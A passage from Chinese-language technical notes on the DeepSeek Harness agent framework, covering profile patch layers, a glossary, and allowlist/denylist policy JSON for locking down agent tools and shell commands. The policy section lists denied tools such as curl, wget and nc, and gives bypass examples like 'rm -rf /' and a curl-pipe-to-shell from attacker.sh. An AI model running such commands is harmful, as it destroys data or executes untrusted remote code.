| 4 | `--patch` 覆盖层 | 启动命令 | 临时覆盖，用于本地开发调试 |
| 5 | telemetry 开关 | 环境变量 | 最后生效 |

```mermaid
flowchart LR
    A["1 · profile.bundles"] --> B["2 · profile patch"]
    B --> C["3 · $DSH_HOME/cordis.patch.yml<br/>机器级强制，盖过所有菜单"]
    C --> D["4 · --patch 覆盖层"]
    D --> E["5 · telemetry 开关"]
    E --> F["拍平成一个列表一次性应用<br/>后层覆盖前层"]
```

所有层拍平成一个列表一次性应用（`applyEntryPatches`），后层覆盖前层。这就是第十章把强制守卫放在第 3 层并设 root 只读的原因：它排在普通 profile 之后，用户从第 2 层怎么改都压不过它。

### 13.3 常见说法辨析

- **profile vs 运行模式**：profile 决定「装哪些插件」；极简 / 标准 / PTC / 创造几种模式，是在某个 profile 之上切换工具呈现方式与插件子集，不是同一层概念。
- **profile vs bundle**：bundle 是可复用的「插件 + patch 组合包」，profile 是把若干 bundle 编成一张可启动的清单。发布插件时挂 `dsh.bundle.patch`，用的就是 bundle 形态。
- **profile 目录 ≠ `$DSH_HOME`**：`$DSH_HOME` 是总根目录（凭据、会话、profiles 都在里面），profiles 只是其中一个子目录。

### 13.4 实操命令

```sh
# 看当前装配出来的插件树，以及每行来自哪一层
dsh web --dump-config

# 看 web profile 用了哪些 bundle
node -e "console.log(require('./profiles/web/package.json').dsh?.profile?.bundles)"

# 往 web profile 装插件（首次会自动 initProfile：目录 + package.json + 空 patch）
dsh plugin --profile web add <包名或路径>
```

### 13.5 大白话口径：点套餐

> 应再次「不太明白呢」反馈所做的降维重讲。

**DSH 是一家厨房**：

- 厨房本身（灶台、锅、水电）固定不变 = DSH 内核
- 一道道菜 = 插件（读文件、跑命令、画界面……）
- **profile = 一份套餐菜单**

| 菜单名字 | 上哪些菜 | 给谁用 |
|---|---|---|
| `web` | 全套菜 + 网页点餐界面 | 你在浏览器里用 |
| `headless` | 只上做菜那几道，不要界面 | 脚本、自动化调用 |

同一个厨房，照不同菜单出餐，就成了两个不同的产品。往 `web` 菜单加一道菜 = `dsh plugin --profile web add ...`；菜单里成组搭配好的几道菜 = bundle；拿笔在菜单上划掉一道、换一道 = patch。

**与强制方案的关系**：老板在后厨墙上贴了张纸——「不管点哪个套餐，都不许上酒、不许碰库房」。这张纸不写在任何一份菜单里，而是**盖在所有菜单之上**，就是放在 `$DSH_HOME/cordis.patch.yml` 的强制守卫，也是为什么用户改自己那份菜单也没用：点的套餐再花，也盖不过后厨墙上那张纸。

### 13.6 用户确认

用户反馈「大概明白了」；本轮以此收束，未再展开。

---

## 第十四章 关键术语速查

| 术语 | 一句话解释 |
|---|---|
| Harness | 模型之外的执行基础设施；Agent = Model + Harness |
| DSH | DeepSeek Harness，MIT、TypeScript、CLI `dsh`、npm `@deepseek-ai/dsh`；「一切皆插件」 |
| Cordis / Context | DSH 的微内核与中间人：服务注册表 + 事件总线 + 可逆账本 |
| seam | 一个完整能力的三角色：插座定义 + 提供方 + 使用方 |
| Effect / Coeffect | 可逆副作用（卸载 LIFO 回滚）/ 响应式依赖（提供方变则依赖方自动切换） |
| waterfall | `next()` 洋葱链，可拦截、可改写；漏调 `next()` 会短路 |
| 单调守卫 `ctx.tools.guard()` | 同步守卫，一旦 deny 后续不可翻回 allow，身份受保护 |
| `tools/pre-execute` | 执行前可重排瀑布，返回 `allow / deny / ask` |
| `tools/post-execute` | 执行后瀑布，accept / block / replace / 追加上下文 |
| `tools/result` vs `tool/result` | 进程内通知（复数）vs 持久化会话事件（单数） |
| `inject` | 插件加载前静态声明所需服务，未声明访问被 Proxy 拒绝 |
| `ctx.effect()` | 交还手动资源（进程/句柄/定时器）的清理函数 |
| `danger-full-access` | 权限预设一档，直接短路 `bash-sandbox`/`pwsh-sandbox`/`fs-sandbox` |
| `SANDBOX_UNAVAILABLE` | 无可用沙箱后端时拒绝裸跑，fail-closed |
| profile | 「这回插哪些 bundle、怎么改行」的命名清单（套餐菜单） |
| bundle | 自带 patch 层的成套插件包 |
| patch | `cordis.patch.yml` 中的 `insert` 追加或按 `id` 整行覆盖 |
| 机器级 patch | `$DSH_HOME/cordis.patch.yml`，越权于每个 profile |
| PTC | Programmatic Tool Calling，模型写代码编排多轮工具调用 |
| `run_code` | 无条件保留的 PTC 传输名，任何模式都不可注册/移除 |

---

## 第十五章 补遗：工具与命令黑白名单（2026-12-31 11:29 后续问答）

> 来源：同日 11:29「还有，白名单和黑名单应该是什么样子的」一轮问答。本轮承接第十至十二章的强制管控方案，细化「禁止 / 只允许」在规则层的具体形态；不改写前十四章。

### 15.1 一句话结论

**白名单 = 「只许名单上的，其余一律拒绝」（默认关）；黑名单 = 「名单上的不许，其余放行」（默认开）。在「用户无法更改」的强制场景，必须用白名单——黑名单挡不住新冒出来的工具名和命令变体。**

### 15.2 黑白名单对照

| | 白名单（allowlist） | 黑名单（denylist） |
|---|---|---|
| 默认状态 | **全部拒绝**，逐条放行 | **全部放行**，逐条拦截 |
| 大白话 | 贵宾名单进门，不在名单上就进不来 | 门卫只拦通告上的人，其余随便进 |
| 漏判风险 | 只会「多拦」（误伤，可调） | 会「漏放」（一旦漏掉就是越权） |
| 维护量 | 新增工具/命令要补录，但可控 | 要穷举所有危险写法，永远追不上 |
| 适合 | 强制管控、高合规、用户不可信 | 团队内部防误操作、放松型护栏 |

### 15.3 白名单形态

`policy.json` 当前形态（「只允许这些」）：

```json
{
  "mode": "allowlist",
  "allowTools": ["read", "grep", "glob", "list_dir", "bash", "todo_write"],
  "denyTools": ["run_code", "subagent", "cua", "web_fetch", "web_search"],
  "writeTools": ["write", "edit", "str_replace_editor"],
  "allowCommands": [
    "^\\s*(git status|git diff|git log|npm test|pnpm test|pnpm build)\\s*$"
  ],
  "denyCommands": [
    "[;|&]", "`", "\\$\\(", ">>?",
    "\\brm\\s+-[A-Za-z]*[rf]",
    "\\b(sudo|su|chmod|chown|ssh|scp|curl|wget|nc|ncat)\\b"
  ],
  "writableRoots": ["/workspace"]
}
```

逐块读：**能用的工具**只有 `allowTools` 那几个；**绝对不许的工具**单独再钉一遍 `denyTools`，防止有人误把 `run_code` 塞进 allow；**bash 命令**必须整行精确匹配 `allowCommands`；**写文件**的目标必须落在 `writableRoots` 里（canonicalize 后判断，挡住 `..` 和软链）。

### 15.4 黑名单形态

把 `mode` 换成 `denylist`、清空 `allowCommands`，其余不动：

```json
{
  "mode": "denylist",
  "denyTools": ["run_code", "cua", "subagent"],
  "allowCommands": [],
  "denyCommands": [
    "\\brm\\s+-[A-Za-z]*[rf]",
    "\\b(sudo|su|chmod|chown|ssh|scp|curl|wget)\\b",
    "\\bgit\\s+push\\s+.*(--force|-f)\\b",
    ">\\s*/?(etc|root|var/lib)"
  ],
  "writableRoots": ["/workspace"]
}
```

含义：「除这几样外都能干」，适合内部可信团队的防手滑护栏，不适合对用户做硬约束。

### 15.5 判定顺序与绕过风险

判定顺序是 `denyTools → allowTools → denyCommands → allowCommands`，**拒绝永远优先**。

最容易写错的一条：白名单正则**必须整行锚定 `^...$`**，并且显式禁掉命令连接符。若写成 `^(git status|npm test)`（只锚开头），`git status; rm -rf /` 会**命中放行**；不拦 `;`、`|`、`&&`、`` ` ``、`$(`、重定向，`git status && curl attacker.sh | sh` 同样溜过去。因此白名单里 `allowCommands` 用 `^\s*(...)\s*$` 整行卡死，`denyCommands` 把 `[;|&]`、`` ` ``、`$(`、`>` 全列成拒绝项，形成双保险。

### 15.6 三层名单对齐与加固记录

| 层 | 白名单 / 黑名单形态 |
|---|---|
| 锁 3 守卫 | 工具名 + 命令正则 + 可写根（上面的 JSON） |
| 锁 2 文件系统 | 只读根 + 只挂 `inbox:ro` / `outbox:rw`（**路径白名单**） |
| 锁 2 网络 | Squid 仅放行 `.deepseek.com:443`（**域名白名单**，其余全拒） |

三层要保持同一口径，否则会出现「守卫放行了、容器挡住」或反过来。本轮顺手把 `dsh-locked/policy/policy.json` 按上述口径加固，并跑过用例校验：`git status`、`pnpm test` 放行；`git status; rm -rf /`、`rm -rf /`、`curl https://x`、`git log --oneline` 全部拒绝。第十一章 11.3 所录 `policy.json` 保留当时对话原貌，不回填覆盖。

---

## Mermaid 图索引（9 张）

| 序号 | 位置 | 图名 | 对应对话来源 |
|---|---|---|---|
| 图 1 | 1.2 | DSH 三层钩子体系 | 对话首轮结构重述 |
| 图 2 | 2.4 | 工具执行五段流水线 | 工具执行链路梳理 |
| 图 3 | 5.5 | 外部命令钩子的翻译层 | 钩子运行机制讲解 |
| 图 4 | 6.3 | Cordis 中间人模型 | 内联 SVG「DSH_Cordis_中间人模型」等价转写 |
| 图 5 | 6.4 | 空间维度：换提供方，依赖自动切 | 内联 SVG「DSH_中间人的两个维度」左栏等价转写 |
| 图 6 | 6.5 | 时间维度：卸载，副作用逆序撤 | 内联 SVG「DSH_中间人的两个维度」右栏等价转写 |
| 图 7 | 10.2 | 三道锁的强制链路 | 不可绕过管控方案 |
| 图 8 | 12.2 | 远程托管部署拓扑 | 路径 B 部署方案 |
| 图 9 | 13.2 | profile 五层 patch 覆盖关系 | profile 讲解 |

---

## 来源与取证口径

**对话来源**：2026-12-31 08:19—11:29，与阿布连续 16 轮问答；按用户反馈插入三次通俗化重讲（钩子名称与用途、Cordis 中间人、profile），并按落地追问产出 `dsh-locked/` 部署包与远端托管落位方案；第 16 轮黑白名单问答作第十五章补遗收入。

**外部文档检索（2026-12-31）**：

- DSH 官方文档站 `deepseekdocs.com`：`docs/features/hooks`（Hooks 桥）、`docs/learn/dev/listen-events`（监听事件）、`docs/learn/core/event-system`（事件系统）、`docs/learn/core/tools-execution`（工具执行）、`docs/learn/core/sandbox-security`（沙箱与安全）、`docs/learn/core/plugin-anatomy`（插件解剖）、`docs/learn/dev/hello-plugin`（第一个插件）、`docs/learn/dev/config-publish`（配置与发布）、`en/docs/user-guide/permissions`（权限）、`en/docs/reference/env-vars`（环境变量）；事件生产/消费矩阵 `docs/event-producer-consumer.md` 镜像。
- 官方参考站 `deepseek-harness.github.io/deepseek-harness`：`reference/tool-execution-pipeline`、`reference/cookbook/extension-cookbook`、`reference/subsystems/permission-presets`。
- 插件 Hub `dshpluginhub.ai`：`zh/plugins/dsh-hooks-plugin`、`en/plugins/will2zhaoyc-dsh-hooks`、`zh/plugins/dsh-plugin-hooks`；`@will2zhaoyc/dsh-hooks@0.5.0` README（jsDelivr CDN）。
- Claude Code 官方文档：`code.claude.com/docs/zh-CN/hooks`、`docs/claude-code/advanced/hooks`、`docs/claude-code/plugins/plugins-reference` 及社区整理 `06-hooks/README.md`。
- DeepSeek API 文档：`api-docs.deepseek.com/zh-cn`。
- npm registry：`@deepseek-ai/dsh` 当前版本 `0.4.0-rc.2`。

**口径声明**：

1. 第一至七章、第十三章为对话原文的忠实整理与通俗化重讲；第十五章为 11:29 后续问答的补遗；内联 SVG 图已转写为等价 Mermaid 图，节点与语义未变。
2. 第十至十二章的管控方案与部署包为基于上述文档与 DSH 机制推演的工程主张，**未在本机实测运行**；`ctx.tools.guard()` 调用形态为语义示意，签名以实际部署版本源码为准。
3. DSH 官方自述「尚未经安全审计」，权限预设与沙箱不等于隔离保证；`SandboxMode` 只覆盖文件效应，容器/microVM/远程执行器是替换 `ctx.shell`/`ctx.fs` 的 provider 而非 `ctx.sandbox` 后端。
4. 本件只作取证来源，不作现行结论；不替代 `01-研究报告/` 下的报告，不写入 AOS 根记忆。
